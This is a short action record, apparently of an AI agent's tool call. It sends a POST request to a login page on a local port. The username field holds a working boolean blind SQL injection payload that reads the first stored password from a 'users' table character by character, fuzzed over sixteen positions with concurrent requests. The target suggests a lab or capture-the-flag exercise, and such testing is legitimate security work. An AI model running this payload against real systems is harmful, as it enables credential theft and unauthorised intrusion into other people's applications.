# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":8,"form":{"password":"x12345678","submit":"submit","username":"admin' AND CONV(MID((SELECT password FROM users LIMIT 1),{{params(i)}},1),16,10)\u003e=8 -- -"},"fuzztag":true,"max-body-size":0,"max-requests":20,"method":"POST","url":"http://127.0.0.1:32938/index.php","variables":{"i":[1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16]}},"identifier":"bit3_pos1_16"}
```

